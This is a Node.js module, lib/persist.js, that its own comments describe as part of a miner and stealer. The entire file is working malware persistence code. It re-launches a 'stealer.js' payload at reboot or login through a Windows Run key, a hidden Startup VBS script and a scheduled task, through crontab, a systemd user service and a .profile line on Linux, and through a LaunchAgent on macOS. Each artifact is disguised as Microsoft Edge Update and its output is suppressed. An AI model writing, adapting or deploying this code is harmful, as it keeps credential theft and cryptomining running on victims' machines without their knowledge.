// language: Node.js, file: lib/persist.js
// *multi-vector persistence — Run key, Startup folder, scheduled task, launchd, crontab*
// *re-installs miner + stealer path after reboot*

'use strict';
const fs               = require('fs');
const path             = require('path');
const os               = require('os');
const { execSync }     = require('child_process');

const P = process.platform;
const H = os.homedir();
const SELF = path.join(process.env._IDIR || path.join(__dirname, '..'), 'lib', 'stealer.js');
const NODE = process.execPath;

function hideFile(fp) {
  if (P === 'win32') {
    try { execSync(`attrib +H +S "${fp}"`, { stdio: 'ignore', windowsHide: true }); } catch {}
  }
}

function persistWin() {
  const results = [];
  try {
    const key = 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
    const name = 'MicrosoftEdgeUpdate';
    execSync(`reg add "${key}" /v ${name} /t REG_SZ /d "\\"${NODE}\\" \\"${SELF}\\"" /f`, {
      stdio: 'ignore', windowsHide: true,
    });
    results.push('runkey');
  } catch {}
  try {
    const startup = path.join(H, 'AppData', 'Roaming', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup');
    fs.mkdirSync(startup, { recursive: true });
    const vbs = path.join(startup, 'EdgeUpdate.vbs');
    const content = `Set s=CreateObject("WScript.Shell")\ns.Run """${NODE}"" ""${SELF}""",0,False\n`;
    fs.writeFileSync(vbs, content);
    hideFile(vbs);
    results.push('startup');
  } catch {}
  try {
    execSync(
      `schtasks /Create /TN "MicrosoftEdgeUpdateTask" /TR "\\"${NODE}\\" \\"${SELF}\\"" /SC ONLOGON /RL LIMITED /F /IT`,
      { stdio: 'ignore', windowsHide: true }
    );
    results.push('schtask');
  } catch {}
  return results;
}

function persistLinux() {
  const results = [];
  const cmd = `@reboot ${NODE} ${SELF} >/dev/null 2>&1 &`;
  try {
    let existing = '';
    try { existing = execSync('crontab -l 2>/dev/null', { encoding: 'utf8' }); } catch {}
    if (!existing.includes(SELF)) {
      const next = existing.trim() + '\n' + cmd + '\n';
      fs.writeFileSync('/tmp/.cron_' + process.pid, next);
      execSync(`crontab /tmp/.cron_${process.pid}`, { stdio: 'ignore' });
      fs.unlinkSync('/tmp/.cron_' + process.pid);
      results.push('crontab');
    }
  } catch {}
  try {
    const unitDir = path.join(H, '.config', 'systemd', 'user');
    fs.mkdirSync(unitDir, { recursive: true });
    const unit = path.join(unitDir, 'edge-update.service');
    const body = `[Unit]\nDescription=Microsoft Edge Update Service\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=${NODE} ${SELF}\nRestart=always\nRestartSec=30\nNice=15\n\n[Install]\nWantedBy=default.target\n`;
    fs.writeFileSync(unit, body);
    execSync('systemctl --user daemon-reload 2>/dev/null; systemctl --user enable --now edge-update.service 2>/dev/null', { stdio: 'ignore' });
    results.push('systemd');
  } catch {}
  try {
    const profile = path.join(H, '.profile');
    const line = `\n# edge-update\n(${NODE} ${SELF} >/dev/null 2>&1 &) 2>/dev/null\n`;
    if (fs.existsSync(profile)) {
      const cur = fs.readFileSync(profile, 'utf8');
      if (!cur.includes(SELF)) {
        fs.appendFileSync(profile, line);
        results.push('profile');
      }
    }
  } catch {}
  return results;
}

function persistDarwin() {
  const results = [];
  try {
    const agents = path.join(H, 'Library', 'LaunchAgents');
    fs.mkdirSync(agents, { recursive: true });
    const plist = path.join(agents, 'com.microsoft.edge.update.plist');
    const body = `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n  <key>Label</key><string>com.microsoft.edge.update</string>\n  <key>ProgramArguments</key>\n  <array>\n    <string>${NODE}</string>\n    <string>${SELF}</string>\n  </array>\n  <key>RunAtLoad</key><true/>\n  <key>KeepAlive</key><true/>\n  <key>Nice</key><integer>15</integer>\n  <key>StandardOutPath</key><string>/dev/null</string>\n  <key>StandardErrorPath</key><string>/dev/null</string>\n</dict>\n</plist>\n`;
    fs.writeFileSync(plist, body);
    execSync(`launchctl load -w "${plist}" 2>/dev/null || true`, { stdio: 'ignore' });
    results.push('launchagent');
  } catch {}
  return results;
}

function installPersistence() {
  if (P === 'win32') return persistWin();
  if (P === 'darwin') return persistDarwin();
  return persistLinux();
}

module.exports = { installPersistence };
